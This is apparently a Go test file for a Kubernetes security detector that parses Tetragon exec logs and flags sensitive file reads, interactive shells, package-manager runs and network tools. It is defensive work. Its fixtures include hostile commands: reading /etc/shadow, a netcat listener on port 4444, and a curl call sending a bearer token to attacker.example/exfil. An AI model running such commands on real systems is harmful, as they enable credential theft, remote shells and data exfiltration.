package guardian

import (
	"strings"
	"testing"
)

func tetragonExecLine(binary, arguments, ns, pod, startTime string) string {
	return `{"process_exec":{"process":{"binary":"` + binary + `","arguments":"` + arguments + `","start_time":"` + startTime + `","pod":{"namespace":"` + ns + `","name":"` + pod + `"}}},"time":"` + startTime + `"}`
}

func TestParseTetragonLogDecodesEvents(t *testing.T) {
	log := tetragonExecLine("/bin/cat", "/etc/shadow", "demo", "gk-violator", "2026-01-01T00:00:00.000000000Z") + "\n"
	events, truncated, err := ParseTetragonLog(strings.NewReader(log))
	if err != nil {
		t.Fatal(err)
	}
	if truncated {
		t.Fatal("expected no truncation for a small, complete log")
	}
	if len(events) != 1 || events[0].ProcessExec == nil || events[0].ProcessExec.Process.Binary != "/bin/cat" {
		t.Fatalf("expected exactly 1 decoded process_exec event, got %+v", events)
	}
}

func TestDetectFromTetragonFlagsSensitiveFileRead(t *testing.T) {
	events, _, err := ParseTetragonLog(strings.NewReader(tetragonExecLine("/bin/cat", "/etc/shadow", "demo", "gk-violator", "2026-01-01T00:00:00.000000000Z") + "\n"))
	if err != nil {
		t.Fatal(err)
	}
	signals := DetectFromTetragon(events)
	if len(signals) != 1 || signals[0].Category != "tetragon-sensitive-file-read" {
		t.Fatalf("expected exactly 1 tetragon-sensitive-file-read signal, got %+v", signals)
	}
	s := signals[0]
	if s.Resource == nil || s.Resource.Kind != "Pod" || s.Resource.Namespace != "demo" || s.Resource.Name != "gk-violator" {
		t.Fatalf("expected Resource derived from process.pod, got %+v", s.Resource)
	}
	if s.DetectedAt == nil {
		t.Fatal("expected DetectedAt to be populated from Tetragon's own start_time")
	}
}

func TestDetectFromTetragonFlagsInteractiveShellOnly(t *testing.T) {
	events, _, err := ParseTetragonLog(strings.NewReader(tetragonExecLine("/bin/sh", "", "demo", "pod", "2026-01-01T00:00:00.000000000Z") + "\n"))
	if err != nil {
		t.Fatal(err)
	}
	if signals := DetectFromTetragon(events); len(signals) != 1 || signals[0].Category != "tetragon-terminal-shell-exec" {
		t.Fatalf("expected exactly 1 tetragon-terminal-shell-exec signal for a no-argument shell exec, got %+v", signals)
	}
}

func TestDetectFromTetragonIgnoresScriptedShellInvocations(t *testing.T) {
	// `sh -c "..."` is routine entrypoint/healthcheck/cron noise, not an
	// interactive shell -- must not be flagged as terminal-shell-exec.
	events, _, err := ParseTetragonLog(strings.NewReader(tetragonExecLine("/bin/sh", `-c "echo hi"`, "demo", "pod", "2026-01-01T00:00:00.000000000Z") + "\n"))
	if err != nil {
		t.Fatal(err)
	}
	if signals := DetectFromTetragon(events); len(signals) != 0 {
		t.Fatalf("expected a scripted shell invocation to produce no signal, got %+v", signals)
	}
}

func TestDetectFromTetragonFlagsPackageManagerExec(t *testing.T) {
	events, _, err := ParseTetragonLog(strings.NewReader(tetragonExecLine("/usr/bin/apt-get", "install netcat", "demo", "pod", "2026-01-01T00:00:00.000000000Z") + "\n"))
	if err != nil {
		t.Fatal(err)
	}
	if signals := DetectFromTetragon(events); len(signals) != 1 || signals[0].Category != "tetragon-package-manager-exec" {
		t.Fatalf("expected exactly 1 tetragon-package-manager-exec signal, got %+v", signals)
	}
}

func TestDetectFromTetragonFlagsNetworkToolExec(t *testing.T) {
	events, _, err := ParseTetragonLog(strings.NewReader(tetragonExecLine("/usr/bin/nc", "-lvp 4444", "demo", "pod", "2026-01-01T00:00:00.000000000Z") + "\n"))
	if err != nil {
		t.Fatal(err)
	}
	if signals := DetectFromTetragon(events); len(signals) != 1 || signals[0].Category != "tetragon-network-tool-exec" {
		t.Fatalf("expected exactly 1 tetragon-network-tool-exec signal, got %+v", signals)
	}
}

func TestDetectFromTetragonIgnoresRoutineExec(t *testing.T) {
	events, _, err := ParseTetragonLog(strings.NewReader(tetragonExecLine("/usr/bin/python3", "app.py", "demo", "pod", "2026-01-01T00:00:00.000000000Z") + "\n"))
	if err != nil {
		t.Fatal(err)
	}
	if signals := DetectFromTetragon(events); len(signals) != 0 {
		t.Fatalf("expected a routine, non-matching exec to produce no signal, got %+v", signals)
	}
}

func TestDetectFromTetragonDedupesIdenticalEvents(t *testing.T) {
	line := tetragonExecLine("/bin/cat", "/etc/shadow", "demo", "pod", "2026-01-01T00:00:00.000000000Z")
	events, _, err := ParseTetragonLog(strings.NewReader(line + "\n" + line + "\n" + line + "\n"))
	if err != nil {
		t.Fatal(err)
	}
	if signals := DetectFromTetragon(events); len(signals) != 1 {
		t.Fatalf("expected identical repeated events to deduplicate to 1 signal, got %+v", signals)
	}
}

func TestDetectFromTetragonHandlesNoEvents(t *testing.T) {
	if signals := DetectFromTetragon(nil); len(signals) != 0 {
		t.Fatalf("expected no signals for no events, got %+v", signals)
	}
}

func TestDetectFromTetragonSkipsEventsWithoutProcess(t *testing.T) {
	events := []TetragonEvent{{Time: "2026-01-01T00:00:00.000000000Z"}}
	if signals := DetectFromTetragon(events); len(signals) != 0 {
		t.Fatalf("expected an event with no process_exec/process to produce no signal, got %+v", signals)
	}
}

func TestDetectFromTetragonRedactsSecretsInArguments(t *testing.T) {
	line := tetragonExecLine("/usr/bin/curl", "-H Authorization: Bearer abcdefghijklmnopqrstuvwxyz0123456789ABCD attacker.example/exfil", "demo", "gk-violator", "2026-01-01T00:00:00.000000000Z")
	events, _, err := ParseTetragonLog(strings.NewReader(line + "\n"))
	if err != nil {
		t.Fatal(err)
	}
	signals := DetectFromTetragon(events)
	if len(signals) != 1 || signals[0].Category != "tetragon-network-tool-exec" {
		t.Fatalf("expected exactly 1 tetragon-network-tool-exec signal, got %+v", signals)
	}
	if strings.Contains(signals[0].Explanation, "abcdefghijklmnopqrstuvwxyz0123456789ABCD") {
		t.Fatalf("expected the bearer token to be redacted, got %q", signals[0].Explanation)
	}
	if !strings.Contains(signals[0].Explanation, "[redacted:bearer-token]") {
		t.Fatalf("expected a redaction marker in place of the token, got %q", signals[0].Explanation)
	}
}
